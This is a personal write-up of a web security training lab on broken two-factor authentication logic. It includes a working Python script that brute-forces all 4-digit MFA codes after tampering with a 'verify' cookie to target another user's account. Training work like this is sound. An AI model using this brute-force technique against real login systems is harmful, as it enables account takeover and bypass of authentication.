## Lab: 2FA broken logic

- **Vulnerability:** Two-factor authentication vulnerability due to flawed logic

- **Payload/Technique:**
  - import requests

    url = "https://0afc00ab0340c8ef80ef17ab00e90033.web-security-academy.net/login2"
    code = ""

    print("[*] Starting brute-force... This may take a while. Please wait!!!")

    Cookies = {"session": f"aO2fqKaye5vo0jQExt2S7z5GUyKWjHgt", "verify": f"carlos"}

    for i in range(0, 10000):
            formatted_code = f"{i:04d}"

            data = {"mfa-code": formatted_code}

            response = requests.post(url, cookies = Cookies, data = data, allow_redirects =False)

            if response.status_code == 302:
                    print(f"\n[+] Found correct 2FA code: {formatted_code}")
                    print(f"[+] Response headers (look for your new session): \n{response.headers}")
                    code += formatted_code
                    break
            if i % 100 == 0:
                    print(f"Testing code... currently at {formatted_code}", end='\r')
     print(f"We are in, the code is: {code}")



- **What I did:** With Burp running, I Login to the account that was issued to me and investigate the 2FA verification process.
  - I noticed that in the [POST /login2] the [verify] cookie is used to determine which user's account is being accessed.I sent
  - the [GET /login2] request (which actually triggers the server to generate and send a new code to that user in verify cookie)
  - to Burp repeater and changed the verify cookie from wiener to carlos. I would've use Burp intruder to brute-force the 2FA
  - code but it is heavily throttle in the community edition. Instead I wrote the  Python script above to automate the brute-force,
  - copy the session key, set the verify to carlos and brute-force the code. After the attack is finished, I load the 302 response
  - in the browser and clicked MY account to solve the lab.   

- **Why it worked:** The 2FA verification step trusted the client-supplied [verify] cookie to determine whose account was being
  - checked, rather than tying that identity to the server-side session established at login. Once you controlled that cookie
  - value on the request that actually generates a fresh code, you could redirect code generation to anyaccount, including on
  - you don't own.

- ***Key concept:** Brute-force or script failing to find a correct answer doesn't always mean the logic is wrong; sometimes the 
  - the wrong step in a multi-request flow is being manipulated, not the final verification step itself. Multi-step auth flows
  - (login, then 2FA) often split "generate" and "verify" into two separate requests - identify both before attacking either

- **Obstacle faced:** Manipulating the verify cookie on the POST request(which sumits the guessed code) instead of the GET request 
  - (which actually generates and sends a new code for whichever account the cookie points to). Brute-forcing ran correctly but always 
  - against the wrong account's active code, because the account that last triggered the GET was still wiener, not carlos.

- **Real world relevance:** Many websites design multi-step features (like Login -> 2FA or
  - Password Reset -> Token Verification) by passing user identities back and forth in 
  - temporary cookies or hidden parameters. In the real world, developers often forget 
  - that hackers can modify cookies. If a banking app or corporate dashboard relies on a
  - cookie to remember who is currently logging in rather than forcing the server to 
  - securely track the user, an attacker can modify that cookie to guess 2FA codes for an
  - executive's account and completely bypass security protections. 
